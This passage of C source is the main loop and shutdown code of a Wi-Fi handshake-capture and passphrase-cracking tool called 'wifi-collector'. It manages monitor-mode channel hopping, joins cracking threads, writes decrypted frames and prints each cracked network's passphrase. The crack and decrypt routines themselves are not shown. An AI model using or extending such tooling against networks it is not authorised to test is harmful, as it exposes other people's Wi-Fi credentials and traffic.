    if (do_hop) pthread_create(&hop_th,NULL,channel_hopper,NULL);
    if (opt.coordinator) pthread_create(&dir_th,NULL,coordinator_thread,NULL);

    if (!opt.no_tui) tui_start();
    /* main loop: render TUI + poll 'q' */
    while (!g_quit) {
        if (!opt.no_tui) {
            tui_render();
            struct pollfd pfd={0,POLLIN,0};
            if (poll(&pfd,1,250)>0 && (pfd.revents&POLLIN)) { char c; if (read(0,&c,1)==1) {
                int pf=atomic_load(&g_prompt_freq);
                if (c=='q'||c=='Q') g_quit=1;
                else if (pf && (c=='y'||c=='Y')) {
                    /* re-resolve against the broadcast-confirmed channel map in
                     * case a beacon/SEEN pinned a better channel since the prompt */
                    int lockf=pf;
                    pthread_mutex_lock(&g_lock);
                    net_t *pn=net_get(g_prompt_bssid);
                    if (pn && pn->freq_locked && pn->freq) lockf=pn->freq;
                    pthread_mutex_unlock(&g_lock);
                    atomic_store(&g_pin_freq,lockf); atomic_store(&g_prompt_freq,0);
                    if (wifi_set_channel(opt.iface,lockf)==0) atomic_store(&g_cur_freq,lockf);
                    log_add("pinned collection to ch %d (coordinator)", freq_to_chan(lockf));
                } else if (pf && (c=='n'||c=='N')) {
                    atomic_store(&g_prompt_freq,0); log_add("declined lock to ch %d", freq_to_chan(pf));
                }
            } }
        } else {
            struct timespec t={0,250*1000000}; nanosleep(&t,NULL);
        }
        /* periodic store save */
        static time_t last_save; time_t now=time(NULL);
        if (now-last_save>=30){ last_save=now; pthread_mutex_lock(&g_lock); wd_store_save(&store,0); pthread_mutex_unlock(&g_lock); }
        /* exit when replay finished, ring drained, and cracking settled */
        if (opt.replay && capture_done) {
            pthread_mutex_lock(&r_lock); int empty=(r_count==0); pthread_mutex_unlock(&r_lock);
            pthread_mutex_lock(&crack_lock); int idle=(!current.active && cq_count==0); pthread_mutex_unlock(&crack_lock);
            if (empty && idle) break;
        }
    }
    g_quit=1;
    on_sig(0);
    if (do_hop) pthread_join(hop_th,NULL);
    if (opt.coordinator) pthread_join(dir_th,NULL);
    pthread_join(cap_th,NULL);
    pthread_mutex_lock(&r_lock); capture_done=1; pthread_cond_broadcast(&r_ne); pthread_mutex_unlock(&r_lock);
    pthread_join(proc_th,NULL);
    for (int i=0;i<opt.threads;i++) pthread_join(crk[i],NULL);

    drain_backlog();            /* single-threaded now: flush frames a late crack unlocked */

    if (!opt.no_tui) tui_stop();
    if (out_fp) fclose(out_fp);
    if (raw_fp) fclose(raw_fp);   /* capture thread already joined: safe to close */

    /* restore the interface to its previous mode if we changed it */
    if (mon_changed) {
        if (wifi_restore_iftype(opt.iface, mon_saved) == 0)
            fprintf(stderr, "restored %s to its previous mode\n", opt.iface);
        else
            fprintf(stderr, "WARN: could not restore %s (left in monitor mode)\n", opt.iface);
    }
    pthread_mutex_lock(&g_lock); wd_store_cleanup(&store,90,4); wd_store_save(&store,0); pthread_mutex_unlock(&g_lock);

    /* final summary to stdout */
    printf("\n== wifi-collector summary ==\n");
    if (opt.n_bssid)
        printf("frames captured: %llu (dropped %llu, filtered %llu by --bssid)\n",
               (unsigned long long)atomic_load(&st_captured),(unsigned long long)atomic_load(&st_dropped),
               (unsigned long long)atomic_load(&st_filtered));
    else
        printf("frames captured: %llu (dropped %llu)\n",(unsigned long long)atomic_load(&st_captured),(unsigned long long)atomic_load(&st_dropped));
    printf("decrypted frames written: %llu\n",(unsigned long long)atomic_load(&st_written));
    printf("candidates tried: %llu\n",(unsigned long long)atomic_load(&crack_tried_total));
    for (int i=0;i<n_nets;i++){ char bs[18],ss[40]; macfmt(nets[i].bssid,bs); ssidfmt(nets[i].ssid,nets[i].ssid_len,ss);
        int ch=freq_to_chan(nets[i].freq); char chs[12];
        if (ch) snprintf(chs,sizeof(chs),"ch%d%s",ch,nets[i].freq_locked?"":"?"); else strcpy(chs,"ch?");
        printf("  %s \"%s\"  %s  %s  beacons=%llu enc=%llu dec=%llu\n", bs, ss[0]?ss:"<hidden>",
               nets[i].cracked?"CRACKED":nets[i].have_hs?"handshake":"seen", chs,
               (unsigned long long)nets[i].beacons,
               (unsigned long long)nets[i].enc_frames, (unsigned long long)nets[i].dec_frames);
        if (nets[i].cracked&&nets[i].pass[0]) printf("      passphrase: %s\n", nets[i].pass);
    }
    free(crk);
    wd_store_free(&store);
    return 0;
}
